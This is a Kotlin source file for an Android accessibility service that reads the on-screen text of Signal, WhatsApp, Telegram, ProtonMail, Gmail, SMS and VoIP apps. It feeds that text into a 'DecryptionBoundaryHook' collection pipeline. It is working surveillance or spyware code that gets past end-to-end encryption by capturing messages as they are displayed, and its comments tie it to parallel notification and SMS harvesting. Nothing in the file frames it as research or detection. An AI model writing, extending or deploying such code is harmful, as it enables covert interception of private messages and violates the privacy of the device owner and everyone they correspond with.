package com.myapp.agent.collectors

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.content.ComponentName
import android.content.Context
import android.os.Build
import android.provider.Settings
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import com.myapp.agent.DecryptionBoundaryHook
import java.util.concurrent.ConcurrentHashMap

/**
 * Live decryption-boundary injection for target messaging apps.
 *
 * Android does not allow arbitrary in-process hooks into other APKs without
 * root/instrumentation. The supported boundary is the accessibility tree:
 * when a target app renders plaintext in the UI (composer, bubble, thread),
 * this service walks the node tree and feeds visible text into
 * [DecryptionBoundaryHook] so SessionCollector* drain paths receive real data.
 *
 * Combined with [NotificationPlaintextCapture] this covers:
 *  - on-screen conversation text (this service)
 *  - notification shade text (notification listener)
 *  - SMS provider rows (SessionCollectorSMS / EventDrivenCollector)
 *
 * Requires BIND_ACCESSIBILITY_SERVICE and user-enabled accessibility.
 */
class AccessibilityPlaintextCapture : AccessibilityService() {

    private val lastEmit = ConcurrentHashMap<String, Pair<Long, String>>()

    override fun onServiceConnected() {
        val info = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED or
                AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
                AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                AccessibilityEvent.TYPE_VIEW_FOCUSED or
                AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS or
                AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
            notificationTimeout = 80
            packageNames = TARGET_PACKAGES.keys.toTypedArray()
        }
        serviceInfo = info
        Log.i(TAG, "accessibility plaintext capture connected")
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        val pkg = event.packageName?.toString() ?: return
        val source = TARGET_PACKAGES[pkg] ?: return

        val texts = LinkedHashSet<String>()
        event.text?.forEach { c ->
            val s = c?.toString()?.trim().orEmpty()
            if (s.length >= MIN_LEN) texts += s
        }
        event.contentDescription?.toString()?.trim()?.let {
            if (it.length >= MIN_LEN) texts += it
        }

        val root = rootInActiveWindow
        if (root != null && root.packageName?.toString() == pkg) {
            try {
                collectText(root, texts, 0)
            } finally {
                root.recycle()
            }
        } else {
            event.source?.let { node ->
                try {
                    collectText(node, texts, 0)
                } finally {
                    node.recycle()
                }
            }
        }

        if (texts.isEmpty()) return
        val body = texts.joinToString("\n").take(MAX_BODY)
        val now = System.currentTimeMillis()
        val prev = lastEmit[source]
        if (prev != null && prev.second == body && now - prev.first < DEDUPE_MS) return
        lastEmit[source] = now to body
        DecryptionBoundaryHook.dispatch(source, body.toByteArray(Charsets.UTF_8))
        Log.d(TAG, "injected $source (${body.length} chars) from $pkg")
    }

    override fun onInterrupt() {
        Log.i(TAG, "accessibility interrupted")
    }

    private fun collectText(node: AccessibilityNodeInfo, out: MutableSet<String>, depth: Int) {
        if (depth > MAX_DEPTH) return
        val t = node.text?.toString()?.trim().orEmpty()
        if (t.length >= MIN_LEN && !isChromeNoise(t)) out += t
        val d = node.contentDescription?.toString()?.trim().orEmpty()
        if (d.length >= MIN_LEN && !isChromeNoise(d)) out += d
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            try {
                collectText(child, out, depth + 1)
            } finally {
                child.recycle()
            }
        }
    }

    private fun isChromeNoise(s: String): Boolean {
        if (s.length <= 2) return true
        val lower = s.lowercase()
        return lower in UI_CHROME || lower.matches(Regex("^\\d{1,2}:\\d{2}(\\s?[ap]m)?$"))
    }

    companion object {
        private const val TAG = "A11yPlaintextCapture"
        private const val MIN_LEN = 2
        private const val MAX_DEPTH = 18
        private const val MAX_BODY = 8192
        private const val DEDUPE_MS = 750L

        /** package → DecryptionBoundaryHook source id */
        val TARGET_PACKAGES: Map<String, String> = mapOf(
            "org.telegram.messenger" to "telegram",
            "org.telegram.messenger.web" to "telegram",
            "org.thunderdog.challegram" to "telegram",
            "com.whatsapp" to "whatsapp",
            "com.whatsapp.w4b" to "whatsapp",
            "org.thoughtcrime.securesms" to "signal",
            "com.google.android.gm" to "email",
            "com.android.email" to "email",
            "com.google.android.apps.gmail" to "email",
            "ch.protonmail.android" to "protonmail",
            "me.proton.android.drive" to "protonmail",
            "com.google.android.apps.messaging" to "sms",
            "com.android.mms" to "sms",
            "com.google.android.dialer" to "voip",
            "com.android.server.telecom" to "voip",
            "com.skype.raider" to "voip",
            "com.viber.voip" to "voip",
        )

        private val UI_CHROME = setOf(
            "send", "search", "type a message", "message", "messages",
            "today", "yesterday", "online", "last seen", "tap to",
            "you", "photo", "video", "camera", "gallery", "attach",
            "ok", "cancel", "back", "close", "done", "next",
        )

        fun isEnabled(context: Context): Boolean {
            val cn = ComponentName(context, AccessibilityPlaintextCapture::class.java)
            val enabled = Settings.Secure.getString(
                context.contentResolver,
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES,
            ) ?: return false
            val flat = cn.flattenToString()
            return enabled.split(':').any {
                it.equals(flat, ignoreCase = true) ||
                    it.equals(cn.flattenToShortString(), ignoreCase = true)
            }
        }
    }
}
